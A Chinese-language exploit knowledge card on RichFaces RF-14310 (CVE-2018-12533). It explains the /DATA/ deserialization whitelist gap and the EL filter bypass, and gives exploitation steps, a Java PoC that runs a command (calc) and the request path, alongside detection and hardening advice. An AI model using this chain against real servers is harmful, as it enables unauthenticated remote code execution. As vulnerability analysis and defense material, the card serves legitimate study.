---
id: web-java-framework-richfaces-rf14310-paint2d-data-deser-el-rce
title: RichFaces RF-14310：/DATA/ 资源反序列化白名单放行 Paint2DResource$ImageData，_paint MethodBinding 的 EL 注入 RCE
type: scenario
domain: web
path: web/java/framework
technique: richfaces-rf14310-paint2d-resource-el-rce
aliases:
- RF-14310
- CVE-2018-12533
- RichFaces Paint2DResource EL 注入
- ResourceBuilderImpl DATA 反序列化
- Paint2D ResourceBuilderImpl getResourceDataForKey
- ImageData _paint
- LookAheadObjectInputStream 白名单
- 网鼎杯 Vulnfaces
- URL64Codec DATA payload
tags:
- java
- richfaces
- jsf
- a4j
- el-injection
- deserialization
- rce
- framework
- ctf
cve:
- CVE-2018-12533
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
affected_versions: RichFaces 3.x ≤ 3.3.4（原文漏洞描述 RF-14310）
verification:
  verified_by: verifier-V852
  verified_at: '2026-11-16T08:21:09+08:00'
  notes: 已对照原文与23图核对：RF-14310描述'RichFaces 3.x ≤ 3.3.4'见图13，与affected_versions一致；DATA_SEPARATOR_PATTERN/LookAheadObjectInputStream isAssignableFrom白名单/Paint2DResource#send过滤与invoke（图04-08、17-20）、URL64Codec路径（图23）、弹计算器（图22）均一致。补充cve=CVE-2018-12533（NVD确认RF-14310 aka CVE-2018-12533，Paint2DResource /DATA/），原文未提该CVE编号。未执行PoC
---

## 一句话结论

旧版 RichFaces（3.x ≤ 3.3.4）的 A4J 资源路由把 URL 中 `/DATA/<数据>` 之后的内容解密后反序列化，`LookAheadObjectInputStream` 白名单按「基类及其子类」放行，`org.richfaces.renderkit.html.Paint2DResource$ImageData` 恰好在内；而 `Paint2DResource#send` 会从 `ImageData._paint` 还原出 `MethodBinding` 并执行其 EL——构造一个携带恶意 EL 的 `ImageData` 序列化对象，经 Deflater 压缩 + URL64 编码放进 `/DATA/` 路径即触发任意 EL 求值，可执行系统命令（原文在目标上弹出计算器验证）。

## 原理

- **资源请求的 DATA 反序列化**：`org.ajax4jsf.resource.ResourceBuilderImpl#getResourceDataForKey` 用 `DATA_SEPARATOR_PATTERN = Pattern.compile("/DAT(A|B)/")` 匹配资源 key；命中后取分隔符后的 `dataString`（ISO-8859-1 字节）→ `decrypt`；`/DATB/` 直接当字节数组，`/DATA/` 则 `new LookAheadObjectInputStream(new ByteArrayInputStream(objectArray)).readObject()` 反序列化。
- **白名单只限制“基类 + 子类”**：`LookAheadObjectInputStream#resolveClass` 对每个流中类名调用 `isClassValid`，后者用 `baseClass.isAssignableFrom(requestedClass)` 判断，白名单为 `org.ajax4jsf.resource.InternetResource`、`SerializableResource`、`javax.el.Expression`、`javax.faces.el.MethodBinding`、`javax.faces.component.StateHolderSaver`、`java.awt.Color`、`org.richfaces.renderkit.html.Paint2DResource$ImageData`、`org.richfaces.demo.paint2d.PaintData`。因此只要类实现/继承这些基类即可通过——`ImageData`（实现 `SerializableResource`）、`javax.faces.el.MethodBinding` 的子类 `LegacyMethodBinding`、`javax.el.Expression` 系（`MethodExpression` 实现类）、`StateHolderSaver` 全部放行。
- **Paint2DResource#send 的 EL 执行**：`ImageData` 的 `_paint` 字段保存 `StateHolderSaver`，`send` 先 `MethodBinding paint = (MethodBinding) UIComponentBase.restoreAttachedState(...)` 还原对象，再 `String expr = paint.getExpressionString()` 做过滤（正则 `[^\\()]*`：不允许反斜杠与括号；再禁 `.*getClass.*`），最后 `paint.invoke(FacesContext, new Object[]{graphics, data._data})` 执行。`_paint` 完全来自反序列化数据，因此可达任意 EL。
- **绕过过滤**：过滤检查的是 `getExpressionString()` 的返回值，执行用的却是 `invoke()`；使用 `LegacyMethodBinding` 包裹 `OptionalParameterMethodExpression`（`getExpressionString` 返回无括号的无害表达式，`invoke` 先尝试 `withParam`，抛 `MethodNotFoundException` 后回退执行 `withNoParam` 中的恶意表达式）即可让检查看到安全串、实际执行恶意 EL（见关联卡）。
- **载荷格式与路径**：恶意 `ImageData` 序列化后 `Deflater(1)` 压缩，再用 RichFaces 的 `org.ajax4jsf.util.base64.URL64Codec.encodeBase64` 做 URL 安全 base64，拼成 `/DATA/<编码>.jsf`；目标页面的 `<img src="/a4j/s/<版本>org.richfaces.renderkit.html.Paint2DResource/DATA/...">` 给出了完整资源路径前缀（原文为 `/a4j/s/3_3_1.BETA2org.richfaces.renderkit.html.Paint2DResource/`）。
- **旧 CVE 不适用不代表安全**：该版本上 CVE-2013-2165（DATA 反序列化无白名单）已被补丁（白名单存在）挡住；CVE-2015-0279 的 `MediaOutputResource` 类不存在、CVE-2018-14667 的 `UserResource$UriData` 不在白名单——但 RF-14310（CVE-2018-12533）的 `Paint2DResource` 在版本内且其 `ImageData` 在白名单，成为唯一可行链。

## 触发条件

- 目标为 RichFaces 3.x ≤ 3.3.4（原文目标 3.3.1.BETA2，JSF/A4J 架构）。
- `/a4j/s/...` 资源路由可达（A4J 资源服务未关闭），且 `Paint2DResource` 类存在（使用 Paint2D 组件或框架自带）。
- 攻击者能发送任意 URL（无需认证），并能构造/序列化与目标依赖版本兼容的 `ImageData` 对象（`serialVersionUID` 需匹配，可通过引入与目标一致的 tomcat-el-api/依赖解决）。

## 利用步骤

1. **识别**：页面资源 URL 出现 `/a4j/s/<version>org.richfaces.renderkit.html.Paint2DResource/DATA/...` 或 JSF/RichFaces 特征，确认版本 ≤ 3.3.4（如 `richfaces-ui-3.3.1.BETA2.jar`）。
2. **构造恶意 EL**：如 `#{request.getClass().getClassLoader().loadClass("java.lang.Runtime").getMethod("getRuntime").invoke(null).exec("calc")}`；注意过滤禁止 `(`、`\`、`getClass`，需配合「检查/执行不一致」包装器绕过（见关联卡）：withParam 用无害且会抛方法不存在异常的表达式（如末尾加空格的 `#{request.toString }`），withNoParam 放恶意 EL。
3. **构造 ImageData**：反射实例化 `Paint2DResource` 的私有内部类 `ImageData`，设置 `_width`/`_height`/`_data`/`_format=2`/`_bgColor`/`cacheable`，并把 `_paint` 设为 `StateHolderSaver` 包裹的 `LegacyMethodBinding(OptionalParameterMethodExpression(...))`。
4. **序列化与编码**：`ObjectOutputStream` 序列化 `ImageData` → `Deflater(1)` 压缩 → `URL64Codec.encodeBase64` → 拼 `/DATA/<结果>.jsf`，作为资源路径请求（前接从页面获取的 `/a4j/s/<version>org.richfaces.renderkit.html.Paint2DResource`）。
5. **验证**：请求后 EL 执行（原文弹出计算器）；把命令换成读文件/反弹 shell 即可进一步利用。
6. 若序列化时报 `serialVersionUID` 不匹配，引入与目标一致的 `tomcat-el-api` 依赖（或本地补 `serialVersionUID` 的同名类）后重新生成。

## PoC

构造核心（原文 exp 精简，完整代码见文章）：

```java
// 1) 恶意 EL（实际执行侧）
String pocEL = "#{request.getClass().getClassLoader().loadClass(\"java.lang.Runtime\")"
             + ".getMethod(\"getRuntime\").invoke(null).exec(\"calc\")}";
// 检查侧：末尾空格使 invoke 抛 MethodNotFoundException
MethodExpressionImpl safe = new MethodExpressionImpl("#{request.toString }", null, null, null, null,
        new Class[]{OutputStream.class, Object.class});
MethodExpressionImpl evil = new MethodExpressionImpl(pocEL, null, null, null, null,
        new Class[]{OutputStream.class, Object.class});

Constructor<?> c = Class.forName("org.jboss.seam.el.OptionalParameterMethodExpression")
        .getDeclaredConstructor(MethodExpression.class, MethodExpression.class);
c.setAccessible(true);
MethodExpression wrapper = (MethodExpression) c.newInstance(safe, evil);
MethodBinding binding = new LegacyMethodBinding(wrapper);

// 2) StateHolderSaver 包裹后塞进 ImageData._paint，反射设置其余字段
Object paint = Class.forName("javax.faces.component.StateHolderSaver")
        .getDeclaredConstructor(FacesContext.class, Object.class).newInstance(null, binding);
// ... 反射实例化 Paint2DResource 的私有内部类 ImageData，设置 _width/_height/_data/_format/_bgColor/_paint ...

// 3) 序列化 -> Deflater(1) 压缩 -> URL64Codec.encodeBase64
byte[] data = URL64Codec.encodeBase64(zip(serialize(imageData)));
String path = "/DATA/" + new String(data, "ISO-8859-1") + ".jsf";
```

请求形态：

```http
GET /a4j/s/3_3_1.BETA2org.richfaces.renderkit.html.Paint2DResource/DATA/<url64(deflate(serialized))>.jsf HTTP/1.1
Host: target
```

## 变体与关联

- [[web-java-expression-el-filter-expression-mismatch-optionalparam]]：本链所用「检查表达式与执行表达式不一致」绕过的通用原理与最小 PoC。
- [[web-java-expression-el-injection-waf-bypass-scanner-echo]]：EL 注入关键字黑名单的方括号/拼接绕过（针对请求字符串 WAF，与本卡的检查/执行对象不一致不同）。
- [[web-java-expression-el-injection-bufferedinputstream-buf-echo]]：EL 命令回显技巧，可替换本卡 `exec` 后的输出处理。
- 变体：同族旧漏洞可作为背景——CVE-2013-2165（`ResourceBuilderImpl` 无白名单反序列化）、CVE-2015-0279（`MediaOutputResource` 任意 EL）、CVE-2018-14667（`UserResource` 任意 EL），在本目标版本分别因补丁/类缺失/白名单不含 `UserResource$UriData` 不可用。
- 边界：RichFaces 4.x 的对应漏洞（如 CVE-2015-0279）类名与路径不同；白名单/组件使用情况决定链是否可达；`serialVersionUID` 需与目标依赖匹配。

## 检测与防御

- 检测：`/a4j/s/.../DATA/` 或 `/DATB/` 长 base64 路径请求；反序列化异常 `InvalidClassException: Unauthorized deserialization attempt`（白名单拦截）与 `IllegalArgumentException: not allowd execute.`（表达式过滤）日志；RichFaces 版本指纹。
- 修复：升级 RichFaces 到不再受 RF-14310 影响的版本（3.x 停止维护，建议迁移）；关闭不用的 A4J 资源服务/`ResourceBuilderImpl` DATA 支持。
- 加固：反序列化白名单不要放行 `MethodBinding`/`MethodExpression`/`StateHolderSaver` 等可携带表达式的类；表达式执行前对同一解析对象做检查与执行（不要分别取 `getExpressionString` 和 `invoke`）；限制资源路径长度与字符集。
